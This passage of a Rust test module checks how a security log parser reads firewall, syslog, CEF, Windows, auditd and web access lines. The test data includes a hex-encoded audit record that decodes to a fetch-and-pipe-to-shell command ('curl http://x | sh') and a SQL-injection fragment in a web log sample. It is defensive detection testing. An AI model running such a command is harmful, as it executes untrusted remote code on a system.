            ("<14>Dec 24 10:00:00 pa 1,2026/12/24 10:00:00,0070,THREAT,vulnerability,2561,2026/12/24 10:00:00,203.0.113.9,10.0.0.5,0.0.0.0,0.0.0.0,\"a, b\",,,web-browsing,vsys1,out,in,e1,e2,fwd,2026/12/24 10:00:00,1,1,4711,80,0,0,0x0,tcp,reset-both,\"x.example/\",Apache Log4j Remote Code Execution Vulnerability(91991),any,critical,client-to-server,1", "paloalto reset-both - - - 203.0.113.9 10.0.0.5"),
            ("<134>Dec 24 10:00:00 filterlog[55]: 5,,,1000000103,em0,match,block,in,4,0x0,,64,1234,0,DF,6,tcp,60,203.0.113.9,10.0.0.5,4711,22,0,S,1,,64240,,mss", "pfsense block - - - 203.0.113.9 10.0.0.5"),
            ("<134>1 2026-12-24T10:00:00Z gw.example filterlog 55 - - 5,,,02f4bab0,em0,match,block,in,6,0x00,0x00000,1,udp,17,100,fe80::1,ff02::fb,5353,5353,100", "pfsense block - gw.example - fe80::1 ff02::fb"),
            ("Dec 24 10:00:00 web01 kernel: [ 12.345] [UFW BLOCK] IN=eth0 OUT= MAC=aa:bb SRC=203.0.113.9 DST=10.0.0.5 LEN=60 TOS=0x00 PREC=0x00 TTL=50 ID=1 DF PROTO=TCP SPT=4711 DPT=22 WINDOW=1 SYN", "linux-firewall UFW BLOCK - web01 - 203.0.113.9 10.0.0.5"),
            ("Dec 24 10:00:00 mail dovecot: imap-login: Disconnected (auth failed, 3 attempts in 12 secs): user=<mia@x.example>, method=PLAIN, rip=203.0.113.9, lip=10.0.0.1, TLS", "linux-services logon failure mail mia@x.example 203.0.113.9 -"),
            ("Dec 24 10:00:00 mail postfix/smtpd[12]: warning: unknown[203.0.113.9]: SASL LOGIN authentication failed: UGFzc3dvcmQ6, sasl_username=mia", "linux-services logon failure mail mia 203.0.113.9 -"),
            ("Dec 24 10:00:00 db mysqld[9]: 2026-12-24T10:00:00.1Z 12 [Note] [MY-010926] [Server] Access denied for user 'root'@'203.0.113.9' (using password: YES)", "linux-services logon failure db root 203.0.113.9 -"),
            ("Dec 24 10:00:00 db postgres[9]: [3-1] 203.0.113.9(4711) FATAL:  password authentication failed for user \"mia\"", "linux-services logon failure db mia 203.0.113.9 -"),
        ];
        for (line, want) in want {
            let e = p.parse("t", "1".into(), 1_900_000_000_000, line);
            let s = |v: &Option<String>| v.clone().unwrap_or("-".into());
            assert_eq!([e.source.clone(), s(&e.activity), s(&e.outcome), s(&e.host), s(&e.user), s(&e.src_ip), s(&e.dst_ip)].join(" "), want, "{line}");
        }
        let e = p.parse("t", "1".into(), 1_900_000_000_000, want[9].0);
        assert_eq!(e.finding.map(|f| (f.title, f.level)), Some(("Apache Log4j Remote Code Execution Vulnerability(91991)".into(), Level::High)));
        assert_eq!(p.parse("t", "1".into(), 1_900_000_000_000, want[0].0).time, 1_797_000_000_000, "nanoseconds");
        for l in ["key=value", "a=b said mia", "x = 1 y = 2", "Dec 24 10:00:00 h app: a=1 b=2 c=3"] {
            assert_ne!(decode(l, NOW, 0).0, "kv", "{l}");
        }
        assert_eq!(decode("a=1 b=\"x y\" c= d=\"q \\\" r\" a=2", NOW, 0).1, *serde_json::json!({"a": "1", "b": "x y", "c": "", "d": "q \" r"}).as_object().unwrap());
    }

    /// The lines of server/tests/parsers.yml. What a parser really says is printed when it differs.
    #[test]
    fn every_parser_says_what_its_lines_mean() {
        let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("..");
        let p = Parsers::load(&root.join("parsers")).unwrap();
        let all: Vec<BTreeMap<String, Value>> = yaml_serde::from_str(&std::fs::read_to_string(root.join("server/tests/parsers.yml")).unwrap()).unwrap();
        let (mut wrong, mut seen) = (String::new(), std::collections::HashSet::new());
        for c in &all {
            let line = c["line"].as_str().unwrap();
            let e = p.parse("t", "1".into(), 1_766_404_800_000, line);
            let s = |v: &Option<String>| v.clone().unwrap_or("-".into());
            let when = if e.time == e.received { "-".into() } else { chrono::DateTime::from_timestamp_millis(e.time).unwrap().to_rfc3339() };
            let level = e.finding.as_ref().map_or("-", |f| f.level.as_str());
            let got = [e.source.clone(), s(&e.activity), s(&e.outcome), s(&e.host), s(&e.user), s(&e.src_ip), s(&e.dst_ip), level.into(), when].join(" ");
            if c["want"] != got {
                wrong += &format!("{got}\n    {line}\n");
            }
            seen.insert(e.source);
        }
        assert!(wrong.is_empty(), "\n{wrong}");
        // Our agents and Windows have tests of their own.
        let without: Vec<&str> = p.0.iter().map(|p| p.def.id.as_str()).filter(|id| !seen.contains(*id) && !id.starts_with("nabasiem-") && *id != "windows").collect();
        assert!(without.is_empty(), "no line for {without:?}");
    }

    #[test]
    fn packed_records_are_unpacked() {
        assert_eq!(unfold(r#" {"Records": [{"a":1}, {"b":[2]}, 3]}"#).unwrap(), [r#"{"a":1}"#, r#"{"b":[2]}"#]);
        assert_eq!(unfold(r#"{"records":[]}"#).unwrap().len(), 0);
        for l in [r#"{"a":1,"Records":[{"b":1}]}"#, r#"{"Records":7}"#, r#"{"Records":[{"#, "plain", "{}"] {
            assert!(unfold(l).is_none(), "{l}");
        }
        let m = serde_json::json!({"a": [{"b": "x"}, ["y"]], "n": [null]});
        let m = m.as_object().unwrap();
        assert_eq!((get_str(m, "a.0.b").as_deref(), get_str(m, "a.1.0").as_deref()), (Some("x"), Some("y")));
        assert!(["a.2.b", "a.b", "a.0.c", "n.0", "a.-1", "a."].iter().all(|p| get(m, p).is_none()));
    }

    #[test]
    fn windows_events_mean_the_same_in_every_layout() {
        let p = Parsers::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../parsers")).unwrap();
        let ch = "Microsoft-Windows-Sysmon/Operational";
        let data = serde_json::json!({"UtcTime": "2026-12-01 10:00:00.123", "Image": "C:\\a.exe", "CommandLine": "a.exe -x", "User": "CORP\\mia"});
        let mut flat = data.clone();
        flat["Channel"] = ch.into();
        flat["EventID"] = 1.into();
        flat["Computer"] = "PC7".into();
        let layouts = [
            flat,
            serde_json::json!({"Channel": ch, "EventID": 1, "Computer": "PC7", "EventData": data}),
            serde_json::json!({"Event": {"System": {"Channel": ch, "EventID": {"#text": 1, "#attributes": {"Qualifiers": 0}}, "Computer": "PC7"}, "EventData": data}}),
            serde_json::json!({"@timestamp": "2026-12-01T10:00:00.123Z", "winlog": {"channel": ch, "event_id": 1, "computer_name": "PC7", "event_data": data}}),
        ];
        for l in layouts {
            let e = p.parse("t", "1".into(), 1_900_000_000_000, &l.to_string());
            assert_eq!((e.product.as_deref(), e.service.as_deref(), e.category.as_deref()), (Some("windows"), Some("sysmon"), Some("process_creation")), "{l}");
            assert_eq!((e.host.as_deref(), e.user.as_deref(), e.cmdline.as_deref()), (Some("PC7"), Some("CORP\\mia"), Some("a.exe -x")));
            assert_eq!(e.time, 1_796_119_200_123);
            assert_eq!(e.fields["EventID"], 1, "rules look for EventID");
        }
        // Event numbers repeat between logs, so the log must decide first.
        let e = p.parse("t", "1".into(), 0, r#"{"Channel":"System","EventID":1,"Computer":"PC7"}"#);
        assert_eq!((e.service.as_deref(), e.category), (Some("system"), None));
        let e = p.parse("t", "1".into(), 0, r#"{"Event":{"System":{"Channel":"Security","EventID":1102},"UserData":{"LogFileCleared":{"SubjectUserName":"eve"}}}}"#);
        assert_eq!((e.user.as_deref(), e.activity.as_deref()), (Some("eve"), Some("clear_log")));
        let e = p.parse("t", "1".into(), 0, r#"{"Event":{"System":{"Channel":"Security","EventID":4688},"EventData":{"NewProcessName":"C:\\b.exe","New Value":"x"}}}"#);
        assert_eq!((e.process.as_deref(), e.fields["Image"].as_str(), e.fields["NewValue"].as_str()), (Some("C:\\b.exe"), Some("C:\\b.exe"), Some("x")));
    }

    #[test]
    fn syslog_and_year_rollover() {
        let m = syslog("<38>Dec 22 10:00:00 web01 sshd[99]: Failed password for root", NOW, 0).unwrap();
        assert_eq!(m["host"], "web01");
        assert_eq!(m["app"], "sshd");
        assert_eq!(m["pid"], "99");
        assert!(m["syslog_time"].as_i64().unwrap() <= NOW + DAY_MS);
        let m = syslog("<34>1 2026-12-22T10:00:00Z fw1 app 12 - - hello there", NOW, 0).unwrap();
        assert_eq!(m["message"], "hello there");
    }

    #[test]
    fn cef_with_escapes_and_spaces() {
        let (f, m) = decode(r"Dec 22 10:00:00 fw CEF:0|Acme|Wall\|X|1|42|Port scan|8|src=1.2.3.4 msg=a b\=c dst=10.0.0.1", NOW, 0);
        assert_eq!(f, "cef");
        assert_eq!(m["device_product"], "Wall|X");
        assert_eq!(m["msg"], "a b=c");
        assert_eq!(m["dst"], "10.0.0.1");
        assert_eq!(m["host"], "fw");
    }

    #[test]
    fn hostile_input_never_panics() {
        let p = Parsers(vec![]);
        for l in ["", "{", "{\"a\":", "CEF:0|", "CEF:0|a|b|c|d|e|f|é=ü", "<999>x", "\u{0}\u{202e}", "<34>1 - - - - - "] {
            let e = p.parse("t", "1".into(), NOW, l);
            assert_eq!(e.source, "unparsed");
        }
        let long = "é".repeat(MAX_LINE);
        assert!(p.parse("t", "1".into(), NOW, &long).raw.len() <= MAX_LINE);
    }

    #[test]
    fn an_agents_line_keeps_its_origin_and_others_cannot_fake_one() {
        let p = Parsers::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../parsers")).unwrap();
        let at = |l: &str| p.parse("t", "1".into(), NOW, l);
        let from = |l: &str| at(&wrap("web01", "/var/log/x.log", 21_600, l));

        let e = from("something no parser knows");
        assert_eq!((e.host.as_deref(), e.raw.as_str()), (Some("web01"), "something no parser knows"));
        assert_eq!(e.origin.unwrap().path, "/var/log/x.log");
        assert_eq!(from("Dec 22 10:00:00 db7 app: hi").host.as_deref(), Some("db7"), "the line knows best");
        assert_eq!(from("Dec 22 10:00:00 localhost app: hi").host.as_deref(), Some("web01"));
        // Classic timestamps are in the sending machine's own time zone.
        assert_eq!(at("Dec 22 10:00:00 a app: hi").time - from("Dec 22 10:00:00 a app: hi").time, 21_600_000);
        assert_eq!(at("2026-12-22T10:00:00Z a app: hi").time, from("2026-12-22T10:00:00Z a app: hi").time);
        // A network sensor reports on others, so its own name must not join incidents.
        assert_eq!(from(r#"{"event_type":"dns","flow_id":1,"src_ip":"10.0.0.4"}"#).host, None);

        let fake = wrap("dc01", "/x", 0, "hi");
        let e = at(plain(&fake));
        assert!(e.origin.is_none() && e.host.is_none(), "{e:?}");
        assert!(from(&fake).origin.unwrap().host == "web01", "only the outer mark counts");
        assert!(at("\u{1e}broken").origin.is_none());
    }

    #[test]
    fn audit_records_become_readable() {
        let p = Parsers::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../parsers")).unwrap();
        let at = |l: &str| p.parse("t", "1".into(), 1_900_000_000_000, &wrap("web01", "/var/log/audit/audit.log", 0, l));
        let e = at(r#"type=EXECVE msg=audit(1797963431.772:105): argc=3 a0="sh" a1="-c" a2=6375726C20687474703A2F2F78207C207368"#);
        assert_eq!((e.source.as_str(), e.cmdline.as_deref(), e.time), ("linux-auditd", Some("sh -c curl http://x | sh"), 1_797_963_431_772));
        assert_eq!((e.fields["type"].as_str(), e.fields["a0"].as_str(), e.host.as_deref()), (Some("EXECVE"), Some("sh"), Some("web01")), "the names public rules use");
        let e = at(r#"type=SYSCALL msg=audit(1797963431.772:105): arch=c000003e syscall=59 success=yes exit=0 a0=7ffd1234 ppid=7 pid=4711 auid=1000 uid=0 comm="sh" exe="/usr/bin/dash" key="exec""#);
        assert_eq!((e.pid, e.ppid, e.process.as_deref(), e.fields["a0"].as_str()), (Some(4711), Some(7), Some("/usr/bin/dash"), Some("7ffd1234")), "a number is not text");
        let e = at("type=USER_AUTH msg=audit(1797963431.772:9): pid=5 uid=0 msg='op=PAM:authentication grantors=? acct=\"eve\" exe=\"/usr/sbin/sshd\" hostname=203.0.113.9 addr=203.0.113.9 terminal=ssh res=failed'");
        assert_eq!((e.class_uid, e.activity.as_deref(), e.user.as_deref(), e.src_ip.as_deref(), e.outcome.as_deref()), (3002, Some("logon"), Some("eve"), Some("203.0.113.9"), Some("failure")));
        // A client offers all its keys until one fits. That is no guessing.
        let e = at("type=USER_LOGIN msg=audit(1797963431.772:9): pid=5 uid=0 msg='op=login acct=\"eve\" exe=\"/usr/lib/openssh/sshd-session\" hostname=? addr=203.0.113.9 terminal=sshd res=failed'");
        assert_eq!((e.activity.as_deref(), e.outcome.as_deref(), e.only_claims_user()), (Some("offer_key"), Some("unknown"), true));
        let e = at("type=USER_LOGIN msg=audit(1797963431.772:9): pid=5 uid=0 msg='op=login acct=\"eve\" exe=\"/usr/bin/login\" hostname=? addr=? terminal=/dev/tty1 res=failed'");
        assert_eq!((e.activity.as_deref(), e.outcome.as_deref()), (Some("logon"), Some("failure")));
        assert_eq!(at("node=db7 type=PROCTITLE msg=audit(1.5:1): proctitle=6C73002D6C").cmdline.as_deref(), Some("ls -l"));
        assert_eq!(at("type=x is no audit record").source, "unparsed");
    }

    #[test]
    fn only_an_agent_can_send_agent_events() {
        let p = Parsers::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../parsers")).unwrap();
        let l = r#"{"nabasiem_event":"process_start","os":"linux","Image":"/bin/x","ProcessId":7,"ParentProcessId":3}"#;
        let from = |path: &str| p.parse("t", "1".into(), NOW, &wrap("web01", path, 0, l));
        let e = from("nabasiem-agent");
        assert_eq!((e.product.as_deref(), e.category.as_deref(), e.pid, e.ppid, e.host.as_deref()), (Some("linux"), Some("process_creation"), Some(7), Some(3), Some("web01")));
        assert_eq!(from("/var/www/app.log").source, "unparsed", "a log file must not pose as the agent");
        assert_eq!(p.parse("t", "1".into(), NOW, l).source, "unparsed");
    }

    #[test]
    fn web_access_logs_carry_the_names_rules_use() {
        let p = Parsers::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../parsers")).unwrap();
        let at = |l: &str| p.parse("t", "1".into(), NOW, l);
        let e = at(r#"203.0.113.9 - bob [22/Dec/2026:04:26:40 +0600] "GET /a.php?id=1%20UNION HTTP/1.1" 200 12 "https://x/?a=\"b" "curl/8 (\"q\")""#);
        assert_eq!((e.source.as_str(), e.category.as_deref(), e.src_ip.as_deref(), e.user.as_deref()), ("web-access", Some("webserver"), Some("203.0.113.9"), Some("bob")));
        assert_eq!((&e.fields["cs-method"], &e.fields["cs-uri-stem"], &e.fields["cs-uri-query"], &e.fields["sc-status"]), (&"GET".into(), &"/a.php".into(), &"id=1%20UNION".into(), &"200".into()));
        assert_eq!(e.time, 1_797_892_000_000);
        assert!(e.fields["cs-user-agent"].as_str().unwrap().starts_with("curl"));
        // Scanners send garbage instead of a request. The address still matters.
        let e = at(r#"198.51.100.7 - - [22/Dec/2026:04:26:40 +0600] "\x16\x03\x01" 400 157 "-" "-""#);
        assert_eq!((e.source.as_str(), e.src_ip.as_deref(), e.user), ("web-access", Some("198.51.100.7"), None));
    }

    #[test]
    fn forged_future_time_is_ignored() {
        let p = Parsers(vec![Parsers::compile("id: x\nmatch: {format: json}\ntime: [ts]").unwrap()]);
        assert_eq!(p.parse("t", "1".into(), NOW, r#"{"ts":"2099-01-01T00:00:00Z"}"#).time, NOW);
        assert!(p.parse("t", "1".into(), NOW, r#"{"ts":"2026-01-01T00:00:00Z"}"#).time < NOW);
    }

    #[test]
    fn bad_mapping_is_rejected() {
        assert!(Parsers::compile("id: x\nmatch: {}\nmap: {usr: [a]}").is_err());
    }
}
